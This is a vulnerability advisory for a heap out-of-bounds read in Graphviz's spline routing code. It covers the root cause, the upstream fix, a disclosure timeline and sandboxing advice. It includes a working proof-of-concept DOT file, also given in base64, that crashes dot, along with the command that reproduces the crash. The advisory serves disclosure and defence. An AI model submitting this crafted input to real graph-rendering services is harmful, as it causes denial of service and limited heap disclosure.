# Graphviz: Heap Out-of-Bounds Read in `reallyroutespline()`

- **Advisory ID:** MCSAID-2025-022
- **CVE ID:** [CVE-2025-71485](https://www.cve.org/CVERecord?id=CVE-2025-71485)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** Medium (CVSS 6.1 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:H)
- **CVSS 4.0:** 6.9 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:L/VI:N/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Heap out-of-bounds read leading to denial of service and limited information disclosure
- **Current state:** Fix released by vendor in Graphviz 16.1.2
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-125: Out-of-bounds Read](https://cwe.mitre.org/data/definitions/125.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 16.1.2 contains a heap out-of-bounds read in the spline fitting code of the path planning library. `reallyroutespline()` (`lib/pathplan/route.c`) searches for the input point that is farthest from the fitted curve and splits the point list there. If the search does not select any point, the split index keeps its initial value of `-1` and the function reads `inps[-1]` and `inps[-2]`, which lie before the start of the heap-allocated point array.

A crafted DOT file with extreme `fontsize` and `height` values reaches this state. The result is a crash of `dot` or of applications that use `libgvc`, or the use of out-of-bounds heap contents as point coordinates in further routing.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.2 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.2 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.2 as affected.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can make it read up to 32 bytes located before a heap allocation. This crashes the process when the memory is not accessible (denial of service). When it is accessible, the values are interpreted as point coordinates and feed into the spline that is being routed, so a limited amount of heap data may influence, and leak into, the coordinates of the rendered edge. The issue does not write out of bounds.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The reproducer is 134 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

When a single Bézier segment cannot be fitted to the input points, `reallyroutespline()` splits the point list at the point with the largest distance to the candidate curve and recurses on both halves:

`lib/pathplan/route.c` ([Graphviz 16.1.1, lines 129–144](https://gitlab.com/graphviz/graphviz/-/blob/16.1.1/lib/pathplan/route.c#L129-L144)):

```c
  int maxi = -1;
  double maxd = -1;
  for (int i = 1; i < inpn - 1; i++) {
    const double t = tnas[i].t;
    const Ppoint_t p = {
        .x = B0(t) * p1.x + B1(t) * cp1.x + B2(t) * cp2.x + B3(t) * p2.x,
        .y = B0(t) * p1.y + B1(t) * cp1.y + B2(t) * cp2.y + B3(t) * p2.y};
    if ((d = dist(p, inps[i])) > maxd) {
      maxd = d;
      maxi = i;
    }
  }
  free(tnas);
  const int spliti = maxi;
  const Pvector_t splitv1 = normv(sub(inps[spliti], inps[spliti - 1]));
  const Pvector_t splitv2 = normv(sub(inps[spliti + 1], inps[spliti]));
```

`maxi` is only assigned inside the loop when a distance compares greater than `maxd`. If that never happens — the loop body does not run, or no comparison succeeds because the distances are not finite numbers as a result of the extreme sizes in the input — `maxi` remains `-1`. `spliti` is then `-1` and `inps[spliti]` and `inps[spliti - 1]` address the 16-byte `Ppoint_t` elements at indexes `-1` and `-2`.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_04.dot`, reported in [#2746](https://gitlab.com/graphviz/graphviz/-/issues/2746)):

```dot
graph{graph[rankdir="LR"]0[shape="point"]1[height="83000000000"shape="point"]00--1[fontsize=300800000000000000000000000label="e0000"]}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_04.dot <<'EOF'
Z3JhcGh7Z3JhcGhbcmFua2Rpcj0iTFIiXTBbc2hhcGU9InBvaW50Il0xW2hlaWdodD0iODMwMDAw
MDAwMDAic2hhcGU9InBvaW50Il0wMC0tMVtmb250c2l6ZT0zMDA4MDAwMDAwMDAwMDAwMDAwMDAw
MDAwMDBsYWJlbD0iZTAwMDAiXX0=
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_04.dot
```

### ASan output

```
Warning: syntax ambiguity - badly delimited number '300800000000000000000000000l' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_04.dot splits into two tokens
=================================================================
==2018967==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x504000018b00 at pc 0x556d2bcc25c1 bp 0x7ffd49902270 sp 0x7ffd49902260
READ of size 8 at 0x504000018b00 thread T0
    #0 0x556d2bcc25c0 in sub /htp/graphviz/graphviz-git/lib/pathplan/route.c:438
    #1 0x556d2bcc25c0 in reallyroutespline /htp/graphviz/graphviz-git/lib/pathplan/route.c:145
    #2 0x556d2bcc23c3 in reallyroutespline /htp/graphviz/graphviz-git/lib/pathplan/route.c:148
    #3 0x556d2bcc3069 in Proutespline /htp/graphviz/graphviz-git/lib/pathplan/route.c:87
    #4 0x556d2bc21be8 in routesplines_ /htp/graphviz/graphviz-git/lib/common/routespl.c:487
    #5 0x556d2bc2489c in routesplines /htp/graphviz/graphviz-git/lib/common/routespl.c:604
    #6 0x556d2ba87265 in make_regular_edge /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:1893
    #7 0x556d2ba87265 in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:425
    #8 0x556d2ba93e73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #9 0x556d2ba73884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #10 0x556d2ba74896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #11 0x556d2ba74896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #12 0x556d2bba8408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #13 0x556d2ba71834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #14 0x7af45382a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #15 0x7af45382a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #16 0x556d2ba71604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

0x504000018b00 is located 16 bytes before 48-byte region [0x504000018b10,0x504000018b40)
allocated by thread T0 here:
    #0 0x7af4546fc778 in realloc ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:85
    #1 0x556d2bcc3f07 in growops /htp/graphviz/graphviz-git/lib/pathplan/shortest.c:437
    #2 0x556d2bcc5851 in Pshortestpath /htp/graphviz/graphviz-git/lib/pathplan/shortest.c:299
    #3 0x556d2bc214fa in routesplines_ /htp/graphviz/graphviz-git/lib/common/routespl.c:455
    #4 0x556d2bc2489c in routesplines /htp/graphviz/graphviz-git/lib/common/routespl.c:604
    #5 0x556d2ba87265 in make_regular_edge /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:1893
    #6 0x556d2ba87265 in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:425
    #7 0x556d2ba93e73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #8 0x556d2ba73884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #9 0x556d2ba74896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #10 0x556d2ba74896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #11 0x556d2bba8408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #12 0x556d2ba71834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #13 0x7af45382a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #14 0x7af45382a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #15 0x556d2ba71604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

SUMMARY: AddressSanitizer: heap-buffer-overflow /htp/graphviz/graphviz-git/lib/pathplan/route.c:438 in sub
==2018967==ABORTING
```

The read is 16 bytes before the 48-byte point array allocated by the shortest-path code (`growops()`, called from `Pshortestpath()`), i.e. element `inps[-1]`.

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix treats a missing split point as a routing failure and returns an error instead of using the index:

```diff
--- a/lib/pathplan/route.c
+++ b/lib/pathplan/route.c
@@ -139,6 +139,9 @@ static int reallyroutespline(Pedge_t *edges, size_t edgen, Ppoint_t *inps,
     }
   }
   free(tnas);
+  if (maxi < 0) {
+    return -1;
+  }
   const int spliti = maxi;
   const Pvector_t splitv1 = normv(sub(inps[spliti], inps[spliti - 1]));
   const Pvector_t splitv2 = normv(sub(inps[spliti + 1], inps[spliti]));
```

The 16.1.2 changelog lists it as: "A crash during spline routing has been fixed. #2746".

- Upstream fix: [`fbd49b34f14b`](https://gitlab.com/graphviz/graphviz/-/commit/fbd49b34f14b6b4ab69b899b29f66ca0a14da13e) – pathplan reallyroutespline: notice a further error case
- Released in [Graphviz 16.1.2](https://gitlab.com/graphviz/graphviz/-/releases/16.1.2) (2026-11-20)

---

## Recommendations

- Upgrade to Graphviz 16.1.2 or later, or backport the upstream fix listed above.
- Applications that use `libpathplan` directly (`Proutespline()`) on untrusted geometry are affected in the same way and should be updated as well.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issue #2746)
- 2026-11-13 – Fix committed upstream (`fbd49b34`); issue #2746 closed
- 2026-11-20 – Graphviz 16.1.2 released with the fix
- 2026-12-17 – CVE-2025-71485 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2746 – AddressSanitizer: heap-buffer-overflow lib/pathplan/route.c:438 in sub](https://gitlab.com/graphviz/graphviz/-/issues/2746)
- Upstream fix: [pathplan reallyroutespline: notice a further error case](https://gitlab.com/graphviz/graphviz/-/commit/fbd49b34f14b6b4ab69b899b29f66ca0a14da13e)
- Release: [Graphviz 16.1.2](https://gitlab.com/graphviz/graphviz/-/releases/16.1.2)
- CVE record: [CVE-2025-71485](https://www.cve.org/CVERecord?id=CVE-2025-71485)
- VulnCheck advisory: [Graphviz before 16.1.2 Heap Out-of-Bounds Read in reallyroutespline](https://www.vulncheck.com/advisories/graphviz-before-16.1.2-heap-out-of-bounds-read-in-reallyroutespline)
- Marlink Cyber Security Advisory: [MCSAID-2025-022](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-022-graphviz-heap-out-of-bounds-read-reallyroutespline.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
